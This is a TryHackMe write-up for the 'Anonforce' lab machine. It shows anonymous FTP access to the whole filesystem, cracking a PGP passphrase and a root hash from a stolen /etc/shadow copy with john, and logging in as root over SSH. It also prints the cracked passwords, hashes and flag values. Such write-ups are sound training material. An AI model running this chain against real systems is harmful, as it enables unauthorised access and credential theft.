# Anonforce — TryHackMe Writeup

**Challenge:** Anonforce  
**Category:** Linux  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/bsidesgtanonforce](https://tryhackme.com/room/bsidesgtanonforce)  
**Target OS:** Linux (Ubuntu 16.04)  
**Writeup by:** zham

**Flags:**
- User Flag: `606083fd33beb1284fc51f411a706af8`
- Root Flag: `f706456440c7af4187810c31c6cebdce`

---

## Description

"boot2root machine for FIT and bsides guatemala CTF"

A Linux boot2root machine where anonymous FTP exposes the entire filesystem. The path to root involves downloading a PGP-encrypted backup, cracking the passphrase, decrypting a shadow file, cracking the root password hash, and SSHing in as root.

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `nmap`, `ftp`, `gpg2john`, `john`, `gpg`, `ssh`

---

## Background Knowledge (Read This First!)

### What is FTP Anonymous Login?

FTP (File Transfer Protocol) is a network service used to transfer files between machines. When a server is configured to allow anonymous login, anyone can connect without a password — just use `anonymous` as the username and leave the password blank. If the server exposes the full filesystem instead of a restricted directory, the attacker can browse and download any file they have read access to, including sensitive files like `/etc/shadow`.

### What is PGP?

PGP (Pretty Good Privacy) is an encryption standard used to protect files and messages. A PGP-encrypted file can only be decrypted by someone who has the correct private key. The private key itself is usually protected by a passphrase. If the passphrase is weak, it can be cracked with a wordlist attack using tools like `gpg2john` and `john`.

### What is /etc/shadow?

`/etc/shadow` is a file on Linux systems that stores password hashes for all user accounts. It is normally only readable by root. If an attacker gets a copy of this file, they can take it offline and attempt to crack the hashes using a wordlist — a process called offline password cracking. Once a hash is cracked, the attacker has the actual plaintext password for that account.

### What is John the Ripper?

John the Ripper (john) is a password cracking tool. It takes a file containing a password hash and tries to find the original plaintext password by hashing entries from a wordlist and comparing them. The most commonly used wordlist in CTFs is `rockyou.txt`, which contains millions of real-world passwords leaked from data breaches.

`gpg2john` is a companion tool that converts a PGP private key into a hash format that John can crack.

### What is SSH?

SSH (Secure Shell) is a protocol for logging into a remote Linux machine over the network. Once we have the root password, we can use SSH to log in directly as root and read the final flag.

---

## Step 1: Connect to TryHackMe VPN

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ sudo openvpn /media/sf_downloads/ap-south-1-mimikatzhi-regular.ovpn
```

I wait until I see:

```
Initialization Sequence Completed
```

I keep this terminal open and open a new terminal for the next steps.

---

## Step 2: Scan the Target with Nmap

I run an nmap scan to find open ports and services:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ nmap -sV -sC 10.49.180.220
Starting Nmap 7.94 ...

21/tcp open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8
```

Two ports are open. Port 21 is FTP with anonymous login enabled, and nmap already tells me the full directory listing is exposed. Port 22 is SSH — that will be useful later when I have credentials. I also notice a directory called `notread` in the FTP listing.

---

## Step 3: Login via FTP and Get the User Flag

I connect to FTP using the anonymous credentials:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ ftp 10.49.180.220
Connected to 10.49.180.220.
220 (vsFTPd 3.0.3)
Name (10.49.180.220:zham): anonymous
331 Please specify the password.
Password:
230 Login successful.
```

I navigate to the user's home directory and download the flag:

```
ftp> cd home/melodias
ftp> get user.txt
226 Transfer complete.
ftp>
```

Back in my terminal I read it:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ cat user.txt
606083fd33beb1284fc51f411a706af8
```

FLAG 1 (User Flag): `606083fd33beb1284fc51f411a706af8`

---

## Step 4: Download the PGP Files from /notread

Still inside the FTP session, I navigate to the `notread` directory and download both files:

```
ftp> cd /notread
ftp> get backup.pgp
226 Transfer complete.
ftp> get private.asc
226 Transfer complete.
ftp> bye
```

Two files: a PGP-encrypted backup and a PGP private key. The backup is probably something sensitive. The private key lets me decrypt it — but first I need the passphrase.

---

## Step 5: Crack the PGP Passphrase

I convert the private key to a format John can crack using `gpg2john`, then run John against it with rockyou.txt:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ gpg2john private.asc > hash.txt
File private.asc

┌──(zham㉿kali)-[/media/sf_downloads]
└─$ john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (gpg, OpenPGP / GnuPG Secret Key [32/64])
Press 'q' or Ctrl-C to abort, almost any other key for status
xbox360          (anonforce)
1g 0:00:00:00 DONE
```

PGP Passphrase: `xbox360`

John finds it almost instantly. The passphrase was in rockyou.txt.

---

## Step 6: Decrypt the Backup

I import the private key into GPG and decrypt the backup file:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ gpg --import private.asc
gpg: key B92CD1F280AD56CE: public key "anonforce" imported
gpg: key B92CD1F280AD56CE: secret key imported
Enter passphrase: xbox360

┌──(zham㉿kali)-[/media/sf_downloads]
└─$ gpg --decrypt backup.pgp
gpg: encrypted with 1024-bit ELG key, ID 7F6FEA41B94069D4, created 2020-01-11
      "anonforce <anonforce@notreal.com>"

root:$6$07nYFaYf$F4VMaegmz7dKjsTukBLh6cP01iMmL7CiQDt1ycIm6a.bsOIBp0DwXVb9XI2EtULXJzBtaMZMNd2tV4uob5RVM0:18120:0:99999:7:::
daemon:*:17953:0:99999:7:::
bin:*:17953:0:99999:7:::
...
melodias:$1$xDhc6S6G$IQHUW5ZtMkBQ5pUMjEQtL1:18120:0:99999:7:::
```

The backup is a copy of `/etc/shadow`. It contains the password hashes for every user on the machine, including root.

---

## Step 7: Crack the Root Hash

I save the root line to a file and run John against it:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ echo 'root:$6$07nYFaYf$F4VMaegmz7dKjsTukBLh6cP01iMmL7CiQDt1ycIm6a.bsOIBp0DwXVb9XI2EtULXJzBtaMZMNd2tV4uob5RVM0:18120:0:99999:7:::' > roothash.txt

┌──(zham㉿kali)-[/media/sf_downloads]
└─$ john roothash.txt --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (sha512crypt, crypt(3) $6$ [SHA512 256/256 AVX2 4x])
Press 'q' or Ctrl-C to abort, almost any other key for status
hikari           (root)
1g 0:00:00:05 DONE
```

Root Password: `hikari`

---

## Step 8: SSH as Root and Get the Root Flag

I SSH into the machine using the cracked root password:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ ssh root@10.49.180.220
root@10.49.180.220's password: hikari

Welcome to Ubuntu 16.04.6 LTS (GNU/Linux 4.4.0-157-generic x86_64)
root@ubuntu:~#
```

I read the root flag:

```
root@ubuntu:~# cat /root/root.txt
f706456440c7af4187810c31c6cebdce
```

FLAG 2 (Root Flag): `f706456440c7af4187810c31c6cebdce`

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| User Flag | `/home/melodias/user.txt` via FTP | `606083fd33beb1284fc51f411a706af8` |
| Root Flag | `/root/root.txt` via SSH as root | `f706456440c7af4187810c31c6cebdce` |

---

## Attack Chain Summary

```
Nmap scan → FTP anonymous login + SSH
   |
FTP login (anonymous) → full filesystem exposed
   |
/home/melodias/user.txt → User Flag
   |
/notread/backup.pgp + private.asc → PGP encrypted backup
   |
gpg2john + john + rockyou.txt → PGP passphrase: xbox360
   |
gpg --import + gpg --decrypt → /etc/shadow contents with root hash
   |
john + rockyou.txt → root password: hikari
   |
ssh root@target → cat /root/root.txt → Root Flag
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service detection |
| `ftp` | Anonymous login and file download |
| `gpg2john` | Convert PGP private key to crackable hash format |
| `john` | Crack PGP passphrase and root password hash |
| `gpg` | Import key and decrypt the backup |
| `ssh` | Login as root for the final flag |

---

## Key Takeaways

1. **Anonymous FTP is dangerous** — exposing the root filesystem via FTP is a critical misconfiguration that gives attackers read access to almost everything
2. **Hidden directories still get scanned** — nmap's `ftp-anon` script reveals all directory listings including `notread`
3. **PGP passphrases can be cracked** — short or common passphrases in rockyou.txt fall quickly with `gpg2john` and `john`
4. **Getting /etc/shadow is game over** — if an attacker retrieves the shadow file, offline cracking of weak passwords is trivial
5. **Short passwords crack fast** — both `hikari` and `xbox360` were cracked in under 10 seconds using rockyou.txt
6. **Always check for writeable FTP directories** — the `notread` folder was world-writeable, which could also allow uploading malicious files
